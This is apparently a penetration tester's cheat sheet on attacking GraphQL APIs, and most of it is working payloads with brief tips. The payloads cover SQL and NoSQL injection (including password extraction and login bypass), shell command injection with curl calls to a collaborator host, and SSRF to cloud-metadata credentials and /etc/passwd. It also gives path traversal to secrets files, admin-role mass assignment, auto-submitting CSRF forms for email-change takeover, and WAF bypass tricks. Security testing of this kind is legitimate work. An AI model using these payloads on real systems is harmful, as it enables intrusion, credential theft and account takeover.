# Injection via Resolvers & Transport Abuse

GraphQL rarely has its "own" injection — it *carries* your input to a resolver that does
something dangerous with it (SQL, Mongo, shell, HTTP, filesystem), and the transport layer
enables CSRF/WAF-bypass. This file covers reaching those sinks through arguments and
variables, plus GraphQL CSRF and persisted-query/operationName abuse. Legend: `‹…›`
placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## Delivery: arguments vs variables

A payload can go **inline** in the query string or in the JSON **`variables`** object.
Prefer variables when hunting injection:
- **Typed delivery** — `$f: JSON` / `$f: FilterInput` lets you send objects/arrays (needed
  for NoSQL operator injection and type-coercion).
- **WAF evasion** — the query string stays benign; the payload sits in a separate field a
  body-pattern signature may not inspect.
- **Encoding freedom** — no need to escape quotes inside the GraphQL document.

```json
{"query":"query($id:String!){user(filter:$id){email}}","variables":{"id":"' OR 1=1-- -"}}
```

---

## §1 — SQL injection via resolver (→ `../sqli`)

A `filter`/`id`/`search`/`sort`/`where` argument concatenated into SQL. Confirm with the
usual probes, then extract. The GraphQL layer is just the entry point — all of `../sqli`
applies (UNION, error, boolean, time, OOB).
```graphql
{ users(filter:"name='x' OR 1=1-- -"){ id email } }
{ product(id:"1 UNION SELECT username,password FROM users-- -"){ name } }
{ products(sort:"name;SELECT pg_sleep(5)-- -"){ id } }     # time-blind in a sort arg
```
⚑ Numeric-looking `id` args are often unquoted in SQL → try `1 AND 1=1` / `1-0` with no
quotes. Carry quote-heavy payloads in variables to avoid breaking the GraphQL parser.

## §2 — NoSQL injection via resolver (→ `../nosqli`)

Object/`JSON` arguments map onto Mongo/driver operators. This is the GraphQL-native
injection — a typed input field becomes a query operator.
```json
{"query":"query($f:JSON){users(filter:$f){email}}","variables":{"f":{"password":{"$ne":null}}}}
{"query":"query($f:JSON){login(filter:$f){token}}","variables":{"f":{"user":"admin","pass":{"$gt":""}}}}
{"query":"query($f:JSON){notes(filter:$f){body}}","variables":{"f":{"$where":"sleep(3000)||true"}}}
```
⚑ `$regex` on a protected field = char-by-char oracle (parallels Hasura `_regex`, `03` §H1).

## §3 — OS command injection via resolver (→ `../command-injection`)

An argument reaching `exec`/`system`/a shell (ping/convert/dns/pdf/git tools):
```graphql
{ ping(host:"127.0.0.1; id") { output } }
{ dns(domain:"example.com$(whoami)") { records } }
mutation { convertImage(filename:"a.png| curl http://‹ID›.oast.site") { url } }
```
Blind? Use OOB (`; curl http://‹ID›.oast.site`) or time (`; sleep 5`) — see
`../command-injection` for metacharacter/`${IFS}` matrices.

## §4 — SSRF via resolver (→ `../ssrf`) ★

Any argument that becomes a server-side request: `url`, `host`, `uri`, `webhook`,
`callback`, `image`, `avatar`, `src`, `redirect`, import-by-URL, link-preview.
```graphql
{ fetchUrl(url:"http://169.254.169.254/latest/meta-data/iam/security-credentials/"){ body } }
{ linkPreview(url:"http://localhost:6379/"){ title } }
mutation { createWebhook(url:"http://‹ID›.oast.site/ssrf"){ id } }
mutation { importFromUrl(url:"file:///etc/passwd"){ status } }
```
Blind SSRF → point at your collaborator; cloud-metadata pivots and filter bypasses are in
`../ssrf` (IMDSv2, DNS rebinding, IP encodings).

## §5 — Stored / second-order injection via mutation input

A mutation stores your payload; it detonates when rendered or re-queried:
```graphql
mutation { updateProfile(input:{ bio:"<img src=x onerror=print()>" }){ id } }   # stored XSS (→ ../xss)
mutation { createUser(input:{ name:"admin'-- -" }){ id } }                      # second-order SQLi (→ ../sqli)
```
⚑ GraphQL file uploads (`graphql-multipart-request`) are a stored-XSS/upload sink — see
`../file-upload`.

## §6 — Path traversal / LFI via argument (→ `../lfi-path-traversal`)

```graphql
{ report(path:"../../../../etc/passwd"){ content } }
{ template(name:"../../config/secrets.yml"){ body } }
```

## §7 — Variable type-coercion / operation injection

- **Array-where-scalar / coercion** — send `["x"]`/objects where a scalar is declared; loose
  resolvers mis-handle it.
- **Custom-scalar injection** — `JSON`/`Upload`/`Any` scalars pass structured data straight
  to the backend with no GraphQL-level validation.
- **Mass assignment (BOPLA)** — add input fields the UI never sets (`role`, `isAdmin`,
  `balance`); see `04` and `03` §F7.
```json
{"query":"mutation($i:CreateUserInput!){createUser(input:$i){id role}}",
 "variables":{"i":{"name":"x","role":"ADMIN","isVerified":true}}}
```

---

## Transport abuse

### §8 — GraphQL CSRF ★

Preconditions: the endpoint (a) accepts **GET** or **`application/x-www-form-urlencoded`
POST**, and (b) doesn't validate content-type or require a CSRF token. Then a browser can
fire a state-changing operation cross-site.

**GET CSRF** — one link/`<img>`:
```html
<img src="https://‹host›/graphql?query=mutation%7BchangeEmail(email%3A%22attacker%40evil.test%22)%7Bok%7D%7D">
```
**form-urlencoded POST CSRF** — auto-submitting form:
```html
<form action="https://‹host›/graphql" method="POST">
  <input name="query"
   value="mutation{changeEmail(email:&quot;attacker@evil.test&quot;){ok}}">
</form>
<script>document.forms[0].submit()</script>
```
⚑ A JSON-only endpoint that *also* accepts these alternate content-types is the whole bug —
test every method (`02` §A). Chain with a self-XSS or a mutation that grants takeover
(email/password change, add OAuth) for maximum impact.

### §9 — operationName / multi-operation selection

Ship several named operations and select one with `operationName` — smuggles a benign doc
past review while running the real op, and can confuse logging/analytics:
```json
{"query":"query Safe{me{id}} mutation Evil{deleteUser(id:\"2\"){ok}}","operationName":"Evil"}
```

### §10 — Persisted-query (APQ) abuse / WAF bypass ★

Apollo **Automatic Persisted Queries** key a query by `extensions.persistedQuery.sha256Hash`:
the client first sends hash-only; on `PersistedQueryNotFound` it re-sends hash + full
query, which the server stores. Abuse paths:
- **Detect** APQ: a hash-only request returning `PersistedQueryNotFound` confirms it.
- **Register arbitrary queries** under their own hash (the server trusts any
  self-consistent hash+query pair), then replay by hash — inspection keyed only on stored
  hashes misses it.
- **WAF bypass**: WAFs that inspect the `query` field see nothing on hash-only replays.
```json
{"query":"{__typename}","extensions":{"persistedQuery":{"version":1,"sha256Hash":"‹sha256(query)›"}}}
```
⚑ A strict **persisted-query allowlist** (only pre-approved hashes execute) is a *defense*;
APQ (auto-register) is not — distinguish them.

### §11 — Content-type confusion & batching-as-WAF-bypass

Send JSON under `text/plain` or with an odd charset to dodge content-type CSRF checks and
JSON-only WAF rules. Array/alias batching (`05`) is one HTTP request, so request-level WAF,
rate, and anomaly rules never fire on the inner operations.

### §12 — Subscription / WebSocket transport

`graphql-ws` / `subscriptions-transport-ws`: auth enforced only at `connection_init` lets
you subscribe across tenants (data leak) and is a DoS surface. Also try injection via
subscription arguments — same resolver sinks as queries.

Sources: [PortSwigger — GraphQL CSRF & unsanitized arguments](https://portswigger.net/web-security/graphql),
[OWASP GraphQL Cheat Sheet — injection](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html).
Cross-reference `../sqli`, `../nosqli`, `../command-injection`, `../ssrf`, `../xss`,
`../lfi-path-traversal`, `../file-upload`, `../csrf`.
